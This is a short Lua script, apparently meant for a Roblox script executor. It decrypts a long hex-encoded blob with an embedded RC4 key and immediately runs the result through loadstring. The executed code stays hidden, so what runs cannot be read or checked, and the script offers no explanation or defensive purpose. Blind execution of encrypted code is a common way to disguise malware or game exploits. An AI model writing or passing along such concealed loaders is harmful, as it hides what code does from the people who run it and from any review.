--[[ ⚓ El Capitan on top ]]
local k="98a47d411dbaa0cd1ab7bd801cbc7c3d5caf5b7bbf35b0c7ec2a0a9e045a4d68"
local d="f3c3bcd8096e6c1649f976bf034c409a67e7f3cf182e1fe36a2ce22487079f8f3eca817f2f89be1b1c0b824d16c553ba00dac29f2019dc3aabe71a7ae77c479c45762520526a21041828f6370570a8d07c580a54c7e84aa4c6ca474f420769886a9b94ac42cde1137a3a69ef80f8fdd3bd214e4fc0e2792435a26320fb4eb01a755cb982cb62da345a6d26989d22df62999cf2d960bf37e164c2f60e5d42ebf62c1a7e37f56aeeee492da320d060baed16bbd3335a193e96748f137b25041cbdde333862dbdf6b58f4ff4b3920eb698b9c3ff3b48dbc0d1ad5fee610bb190cb7a9ab778463ac55deaecf045683361675af6dc59397371220a969c751f15c88684902b7617562a6fa6aba8e15dc8e83fb4fe6001337f0ef4c3580387e6f8d60e1ccde6187e579d9c003e5747d201a7ebccf3507dd2ddc9e41ecce08172f5699a6be39fa4369b46b76ef17ad99590a691e9919483c59fb564902406f026ff4e4b6a3eedd9b02a0ee4d2679e3de31d0d44e6ab5d3cc7747bb87417dc8d5103bee996e8466315ed964e2c9660c2a1b5b2a1f499c05973a72b8730420910fca83410ec7270f0dac293f0791091dec69407ef4a91c3900949064b7121ca6f9db217fdedb356a4262d0f64e2466e0e2f69d77f9e647f1dabe9898b8d53319c56e4ac88bd875cb"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
